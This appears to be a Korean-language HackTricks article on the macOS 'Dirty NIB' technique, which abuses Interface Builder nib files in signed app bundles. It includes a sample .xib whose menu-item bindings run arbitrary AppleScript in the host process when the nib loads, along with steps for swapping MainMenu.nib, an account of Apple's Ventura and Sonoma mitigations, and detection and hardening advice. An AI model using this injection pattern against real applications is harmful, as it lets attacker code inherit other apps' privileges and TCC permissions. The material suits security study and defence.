# <span class="translation-source-anchor" id="macos-dirty-nib"></span>macOS 더티 NIB

{{#include ../../../banners/hacktricks-training.md}}

더티 NIB는 서명된 macOS 앱 번들 안의 Interface Builder 파일(.xib/.nib)을 악용해 공격자가 제어하는 로직을 대상 프로세스 내에서 실행하고, 그 프로세스의 권한 및 TCC 권한을 물려받는 기법입니다. 이 기법은 처음에 xpn(MDSec)이 문서화했으며, 이후 Sector7이 일반화하고 크게 확장했습니다. Sector7은 macOS 13 Ventura 및 macOS 14 Sonoma에서 Apple이 적용한 완화 조치도 다뤘습니다.<sup>[[1]](#references)[[2]](#references)</sup> 배경 정보와 자세한 분석은 문서 끝의 참고 자료를 확인하세요.

> 요약
> • macOS 13 Ventura 이전: 번들의 MainMenu.nib(또는 시작 시 로드되는 다른 nib)를 교체하면 안정적으로 프로세스 인젝션을 수행하고, 종종 권한 상승까지 할 수 있었습니다.  
> • macOS 13(Ventura)부터, macOS 14(Sonoma)에서 개선된 사항: 최초 실행 시 심층 검증, 번들 보호, Launch Constraints, 그리고 새로운 TCC ‘앱 관리’ 권한은 대부분 다른 앱이 실행 후 nib를 변조하는 것을 방지합니다. 특정한 경우에는 여전히 공격이 가능할 수 있습니다(예: 같은 개발자의 도구가 자체 앱을 수정하는 경우, 또는 사용자가 앱 관리/전체 디스크 접근 권한을 부여한 터미널).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>NIB/XIB 파일이란

Nib(NeXT Interface Builder의 약자) 파일은 AppKit 앱에서 사용하는 UI 객체 그래프를 직렬화한 파일입니다. 최신 Xcode는 편집 가능한 XML .xib 파일을 저장하며, 이를 빌드 시 .nib로 컴파일합니다. 일반적인 앱은 `NSApplicationMain()`을 통해 기본 UI를 로드합니다. 이 함수는 앱의 Info.plist에서 `NSMainNibFile` 키를 읽고 런타임에 객체 그래프를 인스턴스화합니다.

공격을 가능하게 하는 주요 요소:
- NIB 로딩은 NSSecureCoding을 준수하지 않는 Objective-C 클래스도 인스턴스화합니다(Apple의 nib 로더는 `init`/`initWithFrame:`을 사용할 수 없으면 `initWithCoder:`로 대체합니다).
- Cocoa 바인딩을 악용하면 nib가 인스턴스화될 때 메서드를 호출할 수 있으며, 사용자 입력 없이 연쇄 호출을 실행할 수도 있습니다.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>더티 NIB 인젝션 과정(공격자 관점)

Ventura 이전의 전형적인 흐름:
1) 악성 .xib 만들기
- `NSAppleScript` 객체(또는 `NSTask` 같은 다른 ‘가젯’ 클래스)를 추가합니다.
- 페이로드(예: AppleScript 또는 명령 인수)를 제목에 포함하는 `NSTextField`를 추가합니다.
- 바인딩을 통해 대상 객체의 메서드를 호출하도록 연결된 `NSMenuItem` 객체를 하나 이상 추가합니다.

2) 사용자 클릭 없이 자동 실행
- 바인딩을 사용해 메뉴 항목의 대상/셀렉터를 설정한 뒤, 비공개 메서드 `_corePerformAction`을 호출하여 nib가 로드될 때 작업이 자동으로 실행되게 합니다. 이렇게 하면 사용자가 버튼을 클릭할 필요가 없습니다.

.xib 내부에서 자동 실행되는 연쇄 호출의 간단한 예(명확성을 위해 일부 생략):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
이렇게 하면 nib가 로드될 때 대상 프로세스에서 임의의 AppleScript를 실행할 수 있습니다.<sup>[[1]](#references)</sup> 고급 연쇄 호출은 다음과 같은 작업을 수행할 수 있습니다:
- 임의의 AppKit 클래스를 인스턴스화하고(예: `NSTask`), `-launch` 같은 인자 없는 메서드를 호출합니다.
- 위의 바인딩 트릭을 사용해 객체 인수와 함께 임의의 셀렉터를 호출합니다.
- AppleScriptObjC.framework를 로드해 Objective‑C와 연결하고, 선택한 C API도 호출합니다.
- Python.framework가 여전히 포함된 구형 시스템에서는 Python과 연결한 다음 `ctypes`를 사용해 임의의 C 함수를 호출합니다(Sector7의 연구).<sup>[[2]](#references)</sup>

3) 앱의 nib 교체
- target.app을 쓰기 가능한 위치에 복사하고, 예를 들어 `Contents/Resources/MainMenu.nib`를 악성 nib로 바꾼 뒤 target.app을 실행합니다. Ventura 이전에는 Gatekeeper 평가가 한 번 이루어진 뒤, 이후 실행에서는 얕은 서명 검사만 수행했으므로 실행 불가능한 리소스(예: .nib)는 다시 검증되지 않았습니다.

눈에 보이는 테스트를 위한 AppleScript 페이로드 예:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>최신 macOS의 보호 기능(Ventura/Monterey/Sonoma/Sequoia)

Apple은 최신 macOS에서 Dirty NIB의 실현 가능성을 크게 낮추는 몇 가지 시스템 차원의 완화책을 도입했습니다.<sup>[[2]](#references)</sup>
- 최초 실행 시 정밀 검증 및 번들 보호(macOS 13 Ventura)
  - 모든 앱은 처음 실행할 때(격리 여부와 관계없이) 번들의 모든 리소스에 대해 정밀 서명 검사를 받습니다. 그 이후 번들은 보호되며, 동일한 개발자의 앱(또는 앱이 명시적으로 허용한 앱)만 번들 내용을 수정할 수 있습니다. 다른 앱이 다른 앱의 번들에 쓰려면 새로운 TCC “앱 관리” 권한이 필요합니다.
- 실행 제약(macOS 13 Ventura)
  - 시스템 또는 Apple 번들 앱은 다른 위치에 복사해 실행할 수 없습니다. 따라서 OS 앱에서 “/tmp에 복사하고, 패치한 뒤 실행”하는 방법은 차단됩니다.
- macOS 14 Sonoma의 개선 사항
  - Apple은 앱 관리를 강화하고 Sector7이 지적한 알려진 우회 방법(예: CVE‑2023‑40450)을 수정했습니다. Python.framework는 그보다 앞선 macOS 12.3에서 제거되어 일부 권한 상승 공격 경로가 차단되었습니다.
- Gatekeeper/격리 변경 사항
  - 이 기법에 영향을 준 Gatekeeper, 출처 정보 및 평가 변경 사항에 관한 전반적인 설명은 아래에 참조된 페이지를 확인하세요.

> 실제 적용 시 고려 사항
> • Ventura 이상에서는 일반적으로 프로세스에 앱 관리 권한이 있거나 대상과 동일한 Team ID로 서명되어 있지 않으면 타사 앱의 .nib를 수정할 수 없습니다(예: 개발자 도구).  
> • 셸이나 터미널에 앱 관리 또는 전체 디스크 접근 권한을 부여하면, 해당 터미널의 컨텍스트에서 코드를 실행할 수 있는 모든 대상에 이 공격 표면이 사실상 다시 열립니다.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>실행 제약에 대응하기

Ventura부터 실행 제약은 기본 위치가 아닌 곳에서 여러 Apple 앱을 실행하지 못하게 합니다. Apple 앱을 임시 디렉터리에 복사하고 `MainMenu.nib`를 수정한 다음 실행하는 Ventura 이전의 작업 방식을 사용하려 했다면, macOS 13.0 이상에서는 실패할 것으로 예상해야 합니다.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>대상 및 nib 열거(연구/레거시 시스템에 유용)

- UI가 nib 기반인 앱 찾기:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- 번들에서 후보 nib 리소스 찾기:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- 코드 서명 심층 검증(리소스를 변조한 후 다시 서명하지 않았다면 실패함):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> 참고: 최신 macOS에서는 적절한 권한 없이 다른 앱의 번들에 쓰려고 하면 번들 보호/TCC에 의해 차단됩니다.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>탐지 및 DFIR 팁

- 번들 리소스의 파일 무결성 모니터링
  - 설치된 앱에서 `Contents/Resources/*.nib` 및 기타 실행 파일이 아닌 리소스의 mtime/ctime 변경을 감시하세요.
- 통합 로그 및 프로세스 동작
  - GUI 앱 내부에서 예기치 않게 AppleScript가 실행되는 경우와 AppleScriptObjC 또는 Python.framework를 로드하는 프로세스를 모니터링하세요. 예:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- 선제적 평가
  - 리소스가 그대로 유지되는지 확인하기 위해 중요 앱 전체에서 주기적으로 `codesign --verify --deep`를 실행하세요.
- 권한 컨텍스트
  - 어떤 사용자/프로세스에 TCC “앱 관리” 또는 전체 디스크 접근 권한이 있는지 감사하세요(특히 터미널과 관리 에이전트). 범용 셸에서 이러한 권한을 제거하면 Dirty NIB 스타일의 변조를 손쉽게 다시 활성화하는 일을 막을 수 있습니다.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>방어 강화(개발자 및 방어 담당자)

- 프로그래밍 방식 UI를 우선 사용하거나 nib에서 인스턴스화되는 항목을 제한하세요. nib 그래프에 강력한 클래스(예: `NSTask`)를 포함하지 말고, 임의의 객체에서 셀렉터를 간접적으로 호출하는 바인딩도 피하세요.
- 라이브러리 검증이 적용된 강화된 런타임을 도입하세요(최신 앱에서는 이미 표준입니다). 이것만으로 nib 삽입을 막을 수는 없지만, 손쉬운 네이티브 코드 로드를 차단하고 공격자가 스크립트 전용 페이로드를 사용하도록 만듭니다.
- 범용 도구에서 광범위한 앱 관리 권한을 요청하거나 이에 의존하지 마세요. MDM에 앱 관리 권한이 필요한 경우, 해당 권한 컨텍스트를 사용자 주도 셸과 분리하세요.
- 앱 번들의 무결성을 정기적으로 검증하고 업데이트 메커니즘이 번들 리소스를 자동으로 복구하도록 하세요.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>HackTricks 관련 자료

이 기법에 영향을 미치는 Gatekeeper, 격리 및 출처 정보 변경에 대해 자세히 알아보세요:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [xpn – DirtyNIB(Pages 예시가 포함된 원문 글)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – 프로세스 인젝션을 가시화하기: nib 파일을 사용해 모든 macOS 앱 악용하기(2024년 4월 5일)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
